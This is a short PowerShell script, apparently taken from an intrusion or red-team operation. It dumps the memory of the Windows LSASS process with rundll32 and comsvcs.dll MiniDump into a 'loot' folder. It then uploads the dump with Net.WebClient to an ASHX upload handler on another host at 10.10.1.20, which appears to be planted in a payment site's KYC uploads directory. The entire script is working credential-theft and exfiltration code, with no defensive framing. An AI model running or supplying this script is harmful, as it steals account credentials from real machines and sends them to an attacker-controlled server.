$ErrorActionPreference='Continue'
Set-Location C:\
$M='C:\Temp\loot\ws02\mimi'; New-Item -ItemType Directory -Force $M | Out-Null
$p=(Get-Process lsass).Id; "PID=$p"
& cmd.exe /c "C:\Windows\System32\rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $p $M\lsass.dmp full" 2>&1 | Out-String
for($i=0;$i -lt 8;$i++){ Start-Sleep 5; if((Get-Item "$M\lsass.dmp" -EA 0).Length -gt 0){ break } }
"LEN=" + (Get-Item "$M\lsass.dmp" -EA 0).Length
if((Get-Item "$M\lsass.dmp" -EA 0).Length -gt 0){ $wc=New-Object Net.WebClient; $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\i240_ws02__mimi__lsass.dmp',"$M\lsass.dmp") | Out-Null; "UPOK" } else { "NOFILE" }
